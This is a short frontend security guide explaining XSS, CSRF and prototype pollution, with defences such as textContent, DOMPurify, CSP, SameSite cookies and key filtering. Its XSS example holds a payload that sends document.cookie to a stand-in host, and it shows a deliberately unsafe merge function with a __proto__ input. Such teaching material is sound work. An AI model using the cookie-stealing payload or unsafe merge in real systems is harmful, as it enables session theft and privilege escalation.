## XSS: somebody else's script on your page

Cross-site scripting happens when text from a user ends up on a page as code:

```js
// a comment: <img src=x onerror="fetch('https://evil.example?c=' + document.cookie)">
el.innerHTML = comment;     // the script of the attacker runs with the rights of your user
el.textContent = comment;   // safe: shown as text
```

Protection:

1. `textContent` instead of `innerHTML`; frameworks escape by themselves as long as you don't use `dangerouslySetInnerHTML` or `v-html`.
2. If you need HTML from a user (an editor), clean it with a library such as DOMPurify.
3. Check the protocol of links: `javascript:alert(1)` in `href` is code too.
4. A **Content Security Policy** header as the second line of defence.

## CSRF: a request on your behalf

You are logged in to a bank, and a malicious page silently sends a form to it. The browser attaches your cookie. Protection: `SameSite` cookies, CSRF tokens, and no state changes by GET.

## Prototype pollution

A careless deep merge of foreign JSON can change **all** objects:

```js
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object") merge((target[key] ??= {}), source[key]);
    else target[key] = source[key];
  }
}
merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'));
console.log({}.isAdmin); // true: every object in the program is an admin now
```

Skip the keys `__proto__`, `constructor` and `prototype`, or keep the data in a `Map` or in `Object.create(null)`.

## Other rules

- Everything in the browser is visible: no secret keys in frontend code.
- Links to other people's sites with `target="_blank"`: modern browsers add `rel="noopener"` themselves.
- `postMessage`: check `event.origin`.
- `npm audit`, a lock file, and as few dependencies as possible.
- Client checks are for convenience; permissions are checked on the server.
